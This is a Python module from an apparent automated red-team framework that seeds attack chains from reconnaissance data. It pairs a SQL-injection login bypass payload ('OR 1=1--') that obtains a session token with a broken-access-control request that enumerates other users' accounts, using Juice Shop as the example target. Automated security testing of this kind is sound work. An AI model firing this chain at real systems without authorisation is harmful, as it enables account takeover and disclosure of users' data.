"""M03-03 chain discovery: turn the reconnaissance surface into candidate chain *links*.

The chain stage needs links that genuinely interact -- one weakness consuming a capability
another produced -- but the single-weakness engines only emit self-contained PoCs that each
need the login token alone (so they never form a >=2-weakness chain). This module seeds the
missing interacting links from recon:

* an **auth-bypass entry link** for the login endpoint -- a SQL-injection payload that yields
  a session token with no credentials (CWE-89). It requires nothing and *grants* the token,
  so a chain can open with it instead of a legitimate login (the ``red/lab/chain_attack.py``
  pattern, now produced by the campaign itself); and
* a **broken-access-control link** for each privileged collection endpoint found (e.g. Juice
  Shop's ``/api/Users``) -- the obtained session reads the collection and discloses other
  accounts (CWE-285). It *consumes* the token the entry link produced.

These are hypotheses, not findings. :mod:`~red_team.orchestrator.chain_stage` composes them
and verifies each chain live through the unchanged R1 gate; a chain becomes a Finding only if
it replays ``vulnerable`` -- both links firing and the failure assertions not. An interaction
the replay never observes is counted and dropped, never asserted (the anti-hallucination
guarantee, extended to chains). Nothing here opens a socket or invents a capability: it maps
recon facts to the same link shape the chain planner already verifies.
"""

from __future__ import annotations

import re

from red_team.models.asm import AttackSurfaceMap
from red_team.orchestrator.business_logic import VulnInfo
from red_team.orchestrator.chain_planner import ChainLink, LinkStep
from red_team.orchestrator.hypotheses import ProbeKit, _login_spec

__all__ = ["discover_chain_links"]

# A privileged collection endpoint whose path names a user/account directory: a classic
# broken-access-control sink once a session is held.
_PRIVILEGED_RE = re.compile(r"/(?:api|rest)/(users|accounts|customers)\b", re.IGNORECASE)

# The SQLi auth-bypass payload (CWE-89): a tautology that comments out the password check.
_SQLI_PAYLOAD = {"email": "' OR 1=1--", "password": "x"}

_SQLI_VULN = VulnInfo(
    category="web_session",
    name="SQL injection authentication bypass on the login endpoint",
    cwe="CWE-89",
    mitre_attack_id="T1190",  # Exploit Public-Facing Application
    cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
    cvss_score=8.1,
)
_BAC_VULN = VulnInfo(
    category="api_mobile",
    name="Broken access control: a privileged collection enumerates every account",
    cwe="CWE-285",
    mitre_attack_id="T1087",  # Account Discovery
    cvss_vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
    cvss_score=6.5,
)


def _sqli_entry_link(login_url: str, token_path: str) -> ChainLink:
    """The auth-bypass *entry* weakness: a SQLi payload at the login endpoint returns a session
    token with no valid credentials. Requires nothing; grants and extracts the token."""
    return ChainLink(
        name="sqli_login",
        technique="sqli.auth_bypass",
        requires=frozenset(),
        grants=frozenset({"token"}),
        step=LinkStep(
            method="POST",
            url=login_url,
            expected_status=200,
            headers={"Content-Type": "application/json"},
            body=dict(_SQLI_PAYLOAD),
            expected_json_path=token_path,
            extract={"token": token_path},
        ),
        vulnerability=_SQLI_VULN,
        success=(("status", "eq", 200, None),),
        failure=(("status", "eq", 401, None),),
        evidence_type="state_change",
        evidence_detail="a SQL-injection login returned a session token with no credentials",
    )


def _bac_link(url: str, collection: str) -> ChainLink:
    """The consumer weakness: the obtained session reads a privileged collection and discloses
    accounts beyond the caller's own. Terminal -- its ``cross_account`` evidence is the proof.

    ``success`` requires a success envelope *and* a disclosed 11th-account email (cross-account
    enumeration, not merely "read self") -- the same live assertion ``chain_attack.py`` uses."""
    return ChainLink(
        name=f"bac_{collection}",
        technique="bac.user_enumeration",
        requires=frozenset({"token"}),  # consumes the capability the entry link produced
        grants=frozenset({"all_accounts"}),
        step=LinkStep(
            method="GET",
            url=url,
            expected_status=200,
            headers={"Authorization": "Bearer {{cap:token}}"},  # rewritten to {{s1.token}}
            expected_json_path="$.status",
        ),
        vulnerability=_BAC_VULN,
        success=(
            ("json_path_value", "eq", "success", "$.status"),
            ("json_path_value", "ne", "", "$.data[10].email"),
        ),
        failure=(
            ("status", "eq", 401, None),
            ("status", "eq", 403, None),
        ),
        evidence_type="cross_account",
        evidence_detail="an injected session enumerated accounts beyond the caller's own",
    )


def _privileged_collections(asm: AttackSurfaceMap) -> list[tuple[str, str]]:
    """GET endpoints whose path names a user/account collection, deduped by URL."""
    found: dict[str, str] = {}
    for ep in asm.endpoints:
        if ep.method.value != "GET":
            continue
        match = _PRIVILEGED_RE.search(ep.url)
        if match is not None:
            found.setdefault(ep.url, match.group(1).lower())
    return list(found.items())


def discover_chain_links(asm: AttackSurfaceMap, *, kit: ProbeKit | None = None) -> list[ChainLink]:
    """Seed candidate interacting chain links from the recon surface: an auth-bypass entry link
    for the login endpoint plus a broken-access-control link for each privileged collection.

    Returns ``[]`` when there is no login endpoint or no privileged collection -- there is then
    no interacting chain to hypothesise. The links returned are verified live by the chain
    stage; none becomes a Finding unless its chain replays vulnerable."""
    login = _login_spec(asm, kit or ProbeKit())
    if login is None:
        return []
    collections = _privileged_collections(asm)
    if not collections:
        return []
    links = [_sqli_entry_link(login.endpoint.url, login.token_path)]
    links.extend(_bac_link(url, name) for url, name in collections)
    return links
